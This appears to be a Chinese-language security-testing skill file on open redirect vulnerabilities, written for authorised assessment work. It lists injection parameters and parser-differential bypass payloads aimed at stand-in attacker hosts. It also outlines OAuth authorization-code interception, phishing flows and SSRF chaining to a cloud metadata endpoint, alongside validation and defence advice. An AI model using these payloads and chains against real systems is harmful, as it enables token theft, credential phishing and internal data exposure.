---
name: open-redirect
description: 开放重定向测试：用于钓鱼攻击支点、OAuth令牌窃取及白名单绕过
---

# 开放重定向

开放重定向可被用于钓鱼攻击、OAuth/OIDC 授权码和令牌窃取，以及绕过跟随重定向的服务端抓取器中的白名单。应将每个重定向目标视为不可信：进行规范化处理，并按 scheme、主机和路径执行精确的白名单检查。

## 攻击面

**服务端驱动的重定向**
- HTTP 3xx Location

**客户端驱动的重定向**
- `window.location`、meta refresh、SPA 路由器

**OAuth/OIDC/SAML 流程**
- `redirect_uri`、`post_logout_redirect_uri`、`RelayState`、`returnTo`/`continue`/`next`

**多跳链**
- 仅验证第一跳

## 高价值目标

- 登录/登出、密码重置、SSO/OAuth 流程
- 支付网关、邮件链接、邀请/验证
- 取消订阅、语言/区域切换
- `/out` 或 `/r` 重定向器

## 侦察

### 注入点

- 参数：`redirect`、`url`、`next`、`return_to`、`returnUrl`、`continue`、`goto`、`target`、`callback`、`out`、`dest`、`back`、`to`、`r`、`u`
- OAuth/OIDC/SAML：`redirect_uri`、`post_logout_redirect_uri`、`RelayState`、`state`
- SPA：`router.push`/`replace`、`location.assign`/`href`、meta refresh、`window.open`
- 请求头：`Host`、`X-Forwarded-Host`/`Proto`、`Referer`；服务端 Location 回显

### 解析器差异

**用户信息**
- `https://trusted.com@evil.com` → 验证器将主机解析为 trusted.com，浏览器导航至 evil.com
- 变体：`trusted.com%40evil.com`、`a%40evil.com%40trusted.com`

**反斜杠和斜杠**
- `https://trusted.com\evil.com`、`https://trusted.com\@evil.com`、`///evil.com`、`/\evil.com`

**空白字符和控制字符**
- `http%09://evil.com`、`http%0A://evil.com`、`trusted.com%09evil.com`

**片段和查询**
- `trusted.com#@evil.com`、`trusted.com?//@evil.com`、`?next=//evil.com#@trusted.com`

**Unicode 和 IDNA**
- Punycode/IDN：`truѕted.com`（西里尔字母）、`trusted.com。evil.com`（全角点）、尾随点

### 编码绕过

- 双重编码：`%2f%2fevil.com`、`%252f%252fevil.com`
- 大小写混合和 scheme 走私：`hTtPs://evil.com`、`http:evil.com`
- IP 变体：十进制 2130706433、八进制 0177.0.0.1、十六进制 0x7f.1、IPv6 `[::ffff:127.0.0.1]`
- 用户可控的路径基础：`/out?url=/\evil.com`

## 关键漏洞

### 白名单绕过

**常见错误**
- 子字符串/正则包含检查：允许 `trusted.com.evil.com`
- 通配符：`*.trusted.com` 也会匹配 `attacker.trusted.com.evil.net`
- 缺少 scheme 锁定：接受 `data:`、`javascript:`、`file:`、`gopher:`
- 验证器与浏览器之间的大小写/IDN 差异

**稳健的验证**
- 使用单一现代 URL 解析器（WHATWG URL）进行规范化
- 比较精确的 scheme、主机名（IDNA 后）和显式白名单（可包含可选的精确路径前缀）
- 要求使用绝对 HTTPS；拒绝协议相对 `//` 和未知 scheme

### OAuth/OIDC/SAML

**重定向 URI 滥用**
- 使用可信域名上的开放重定向作为 redirect_uri 可实现授权码拦截
- 弱前缀/后缀检查：`https://trusted.com` → `https://trusted.com.evil.com`
- 路径遍历/规范化：`/oauth/../../@evil.com`
- `post_logout_redirect_uri` 的验证通常较为宽松

### 客户端攻击向量

**JavaScript 重定向**
- 使用用户输入的 `location.href`/`assign`/`replace`
- Meta refresh `content=0;url=USER_INPUT`
- SPA 路由器：`router.push(searchParams.get('next'))`

### 反向代理和网关

- Host/X-Forwarded-* 可能改变绝对 URL 的构造方式
- 为链接检查而跟随重定向的 CDN，在链式场景下可能泄露令牌

### SSRF 链式利用

- 服务端抓取器（网页预览器、链接展开器）跟随 3xx 重定向
- 结合白名单域名上的开放重定向，转向内部目标（169.254.169.254、localhost）

## 利用场景

### OAuth 授权码拦截

1. 将 redirect_uri 设置为 `https://trusted.example/out?url=https://attacker.tld/cb`
2. IdP 将授权码发送至 trusted.example，后者将其重定向至 attacker.tld
3. 用授权码换取令牌；证明账户访问能力

### 钓鱼流程

1. 在可信域名上发送链接：`/login?next=https://attacker.tld/fake`
2. 受害者完成身份认证；浏览器导航至攻击者页面
3. 通过克隆的 UI 捕获凭据/令牌

### 内部网络渗透

1. 服务端链接展开器抓取 `https://trusted.example/out?u=http://169.254.169.254/latest/meta-data`
2. 重定向跟随至元数据端点；通过响应时间/响应头确认

## 测试方法论

1. **盘点攻击面** — 登录/登出、密码重置、SSO/OAuth 流程、支付网关、邮件链接
2. **构建测试矩阵** — Scheme x 主机 x 路径的变体及编码/Unicode 形式
3. **对比行为** — 服务端验证结果与浏览器导航结果的差异
4. **多跳测试** — 可信域名 → 重定向器 → 外部
5. **证明影响** — 凭据钓鱼、OAuth 授权码拦截、内部网络出口

## 验证

1. 产生一个通过漏洞面导航至外部域名的最小 URL；包含完整的地址栏截图
2. 使用规范化变体展示如何绕过声明的验证（正则/白名单）
3. 测试多跳：证明仅第一跳被验证，第二跳逃离约束
4. 对于 OAuth/SAML，演示授权码/RelayState 被传递到攻击者控制的端点

## 误报

- 经过稳健规范化后，限制为相对同源路径的重定向
- 具有严格验证器的精确预注册 OAuth redirect_uri
- 使用单一规范化解析器并比较 IDNA 后主机和 scheme 的验证器
- 在导航前向用户显示精确最终目的地的用户提示

## 影响

- 通过钓鱼和 OAuth/OIDC 拦截窃取凭据和令牌
- 服务端抓取器跟随重定向时导致内部数据泄露
- 仅在第一跳执行白名单检查时的策略绕过
- 跨应用信任侵蚀和品牌滥用

## 专家建议

1. 始终将服务端规范化结果与实际浏览器导航进行对比；差异即为绕过途径
2. 尽早尝试用户信息、协议相对、Unicode/IDN 和 IP 数字变体
3. 在 OAuth 中，优先关注 `post_logout_redirect_uri` 及较少讨论的流程；这些通常验证更宽松
4. 跨不同的子域名和路径进行多跳测试
5. 针对 SSRF 链式利用，瞄准已知会跟随重定向的服务
6. 优先使用精确来源的白名单，并可附加可选的路径前缀
7. 为每种运行时（Java、Node、Python、Go）维护一套精选的重定向测试 payload

## 总结

只有在规范化后对最终目的地进行约束时，重定向才是安全的。强制执行精确来源，逐跳验证，并将客户端提供的目标视为不可信——贯穿每一层技术栈。